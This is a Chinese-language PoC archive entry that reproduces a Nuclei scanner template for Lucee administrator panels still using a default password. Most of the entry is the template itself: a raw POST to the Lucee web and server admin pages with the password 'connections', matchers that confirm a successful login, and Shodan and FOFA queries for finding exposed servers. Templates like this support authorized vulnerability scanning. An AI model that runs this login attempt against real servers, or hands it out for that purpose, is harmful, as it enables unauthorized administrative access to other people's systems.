---
title: 'lucee-default-login: Lucee - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Lucee
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/lucee/lucee-default-login.yaml
biupoc_url: https://poc.biu.life/ti/78wnV-qu4Yte5S-GYQ6sXYzC-bPzvPOWw9i-ZWK-XWI_vh_2KaxZzKYU7gZe-XY4rA3jr6DcpTcg
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/lucee/lucee-default-login.yaml
- https://docs.lucee.org/recipes/admin-password.html
- https://dev.lucee.org/t/after-lucee-restart-all-lucee-web-contexts-use-server-admin-password/14720
- https://www.richardherbert.co.uk/articles/lucee-administrator-password/
- https://support.intranetconnections.com/hc/en-us/articles/115012060627-Lucee-Configuration
- https://s4e.io/tools/lucee-default-login-scanner
- https://stackoverflow.com/questions/28587623/reset-lucee-server-admin-password
- https://www.tenable.com/plugins/was/115028
---

# lucee-default-login: Lucee - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/78wnV-qu4Yte5S-GYQ6sXYzC-bPzvPOWw9i-ZWK-XWI_vh_2KaxZzKYU7gZe-XY4rA3jr6DcpTcg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Lucee
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Lucee admin panel using the default login password was discovered.

## PoC

```yaml
id: lucee-default-login

info:
  name: Lucee - Default Login
  author: jpg0mez
  severity: high
  description: |
    Lucee admin panel using the default login password was discovered.
  reference:
    - https://support.intranetconnections.com/hc/en-us/articles/115012060627-Lucee-Configuration
  classification:
    cwe-id: CWE-1392
  metadata:
    verified: true
    max-request: 1
    shodan-query: "html:\"Lucee\""
    fofa-query: "app=\"Lucee-Engine\""
  tags: lucee,default-login,vuln

http:
  - raw:
      - |
        POST {{path}} HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        login_passwordweb={{password}}&lang=en&rememberMe=s&submit=submit

    attack: pitchfork
    payloads:
      path:
        - /lucee/admin/web.cfm
        - /lucee/admin/server.cfm
      password:
        - "connections"

    stop-at-first-match: true
    matchers:
      - type: dsl
        dsl:
          - 'contains(body, "Overview - Lucee Web Administrator")'
          - '!contains(body, "Access is protected")'
          - 'status_code == 200'
        condition: and
# digest: 4a0a00473045022067511f01603c4c82a2972cb5d28f7f7402d98bfba6f35ae8e3907c0859e7e11c02210087dff420101b3e4498627a756353d0d09a2d4c429e5b40120a30bea660028fa3:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_lucee-default-login-lucee-default-login.yaml`](../../pocs/2025/2025_lucee-default-login-lucee-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/lucee/lucee-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/lucee/lucee-default-login.yaml
- https://docs.lucee.org/recipes/admin-password.html
- https://dev.lucee.org/t/after-lucee-restart-all-lucee-web-contexts-use-server-admin-password/14720
- https://www.richardherbert.co.uk/articles/lucee-administrator-password/
- https://support.intranetconnections.com/hc/en-us/articles/115012060627-Lucee-Configuration
- https://s4e.io/tools/lucee-default-login-scanner
- https://stackoverflow.com/questions/28587623/reset-lucee-server-admin-password
- https://www.tenable.com/plugins/was/115028
